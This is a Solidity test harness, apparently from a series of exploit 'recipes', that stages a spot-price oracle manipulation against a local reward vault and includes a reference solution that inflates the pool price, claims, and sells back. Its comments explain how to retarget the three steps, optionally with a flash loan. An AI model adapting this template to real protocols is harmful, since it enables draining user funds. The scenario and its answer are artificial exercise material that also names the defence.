// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import {SpotPool, RewardVault} from "../src/PriceScenario.sol";

interface Vm {
    function deal(address who, uint256 amount) external;
    function startPrank(address who) external;
    function stopPrank() external;
}

// RECIPE FL-R-003: price-manipulation harness.
//
// Shows how a contract that reads an instantaneous spot price (a pool's reserve
// ratio, a single-block oracle) can be fed a price you set yourself. Move the
// price, trigger the victim while the price is wrong, move it back.
//
// What to change for your target:
//   1. _skew()    — the trade or transfer that moves the price source.
//   2. _trigger() — the victim call that reads the price while it is wrong.
//   3. _restore() — unwind the trade (often combined with a flash loan; see FL-R-002).
// The real defence this tests for is a time-weighted or multi-source oracle.

abstract contract PriceScenario {
    Vm internal constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address internal constant PLAYER = address(0xA11CE);
    SpotPool internal pool;
    RewardVault internal vault;
    uint256 internal vaultFunds = 50 ether;

    // 1. Scenario: a pool priced at ~0.01 ETH/token, and a vault that pays 100 tokens' worth.
    function setUp() public {
        vm.deal(address(this), 10 ether);
        pool = new SpotPool{value: 10 ether}(1000e18); // 10 ETH / 1000 tokens = 0.01 ETH each
        vm.deal(address(this), vaultFunds);
        vault = new RewardVault{value: vaultFunds}(pool);
        vm.deal(PLAYER, 100 ether);
    }

    // 2. Win condition: the player drained the vault for far more than the honest reward.
    function _isSolved() internal view returns (bool) {
        return address(vault).balance == 0 && PLAYER.balance > 100 ether;
    }

    // 3. The attempt.
    function _attempt() internal virtual;

    function test_solved() public {
        require(!_isSolved(), "scenario must start unsolved");
        // The honest reward is tiny next to the vault: ~1 ETH out of 50.
        uint256 honest = 100 * pool.tokenPriceInWei();
        require(honest < 2 ether, "honest reward should be small");
        vm.startPrank(PLAYER);
        _attempt();
        vm.stopPrank();
        require(_isSolved(), "win condition not met");
    }
}

contract ReferenceSolution is PriceScenario {
    function _attempt() internal override {
        // 1. Skew: buy a lot of tokens, which lifts the ETH/token spot price.
        uint256 bought = pool.buy{value: 90 ether}();
        // 2. Trigger: claim while the price is inflated, so the reward is huge.
        vault.claim();
        // 3. Restore: sell the tokens back to recover most of the ETH spent.
        pool.sell(bought);
    }
}
